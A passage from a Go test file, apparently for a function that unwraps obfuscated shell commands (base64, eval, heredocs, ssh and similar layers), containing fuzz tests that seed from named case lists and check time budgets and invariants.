	if layers, exhausted := Unwrap("boom", DefaultLimits()); !reflect.DeepEqual(layers, []Layer{orig("boom")}) || !exhausted {
		t.Fatalf("Unwrap = %s, %v", show(layers), exhausted)
	}
	cmd := base64Cases[0].cmd
	if layers, exhausted, err := UnwrapChecked(cmd, testLimits); len(layers) != 2 || exhausted || err != nil {
		t.Fatalf("without a panic: %s, %v, %v", show(layers), exhausted, err)
	}
}

// seeds collects the inputs of the tests above that are small enough to
// seed the fuzzer.
func seeds() []string {
	var out []string
	out = append(out, plainCommands...)
	out = append(out, binaryCommands()...)
	for _, cs := range [][]unwrapCase{
		base64Cases, base32Cases, nestedBase64Cases(), shDashCCases, evalCases, sshCases, heredocCases, interpreterCases,
		hexCases, ansiCases, printfCases, revCases, urlCases, echoCases, pipeCases, genericCases, sanitizeCases,
	} {
		for _, c := range cs {
			out = append(out, c.cmd)
		}
	}
	out = append(out, nestHeredocs(payload, 100)[100], nestBase64(payload, 8)[8])
	return append(out, garbageInputs...)
}

func FuzzUnwrap(f *testing.F) {
	for _, s := range seeds() {
		f.Add(s)
	}
	lim := DefaultLimits()
	f.Fuzz(func(t *testing.T, cmd string) {
		start := time.Now()
		// unwrap, not Unwrap: the recover in UnwrapChecked would hide panics.
		got, _ := unwrap(cmd, newRun(lim))
		if took, bound := time.Since(start), timingtest.Scale(t, 20*lim.Budget); took > bound {
			t.Fatalf("took %v with a budget of %v, bound %v", took, lim.Budget, bound)
		}
		checkInvariants(t, cmd, got, lim)
	})
}

// FuzzUnwrapTightLimits drives the early exits: tiny budgets, MaxBytes and
// MaxDepth, a deadline that may already have passed, and a tick counter
// that puts the first clock read at any step.
func FuzzUnwrapTightLimits(f *testing.F) {
	for i, s := range seeds() {
		f.Add(s, uint16(i), uint16(64), uint8(i), uint8(i), i%2 == 0)
	}
	f.Fuzz(func(t *testing.T, cmd string, budgetMicros, maxBytes uint16, maxDepth, ticks uint8, expired bool) {
		lim := Limits{
			MaxDepth: int(maxDepth % 6),
			MaxBytes: int(maxBytes % 4096),
			Budget:   time.Duration(budgetMicros%5000) * time.Microsecond,
		}
		r := newRun(lim)
		r.ticks = uint(ticks)
		if expired {
			r.deadline = time.Now().Add(-time.Second)
		}
		start := time.Now()
		got, _ := unwrap(cmd, r)
		if took, bound := time.Since(start), timingtest.Scale(t, time.Second); took > bound {
			t.Fatalf("took %v with a budget of %v, bound %v", took, lim.Budget, bound)
		}
		checkInvariants(t, cmd, got, lim)
	})
}
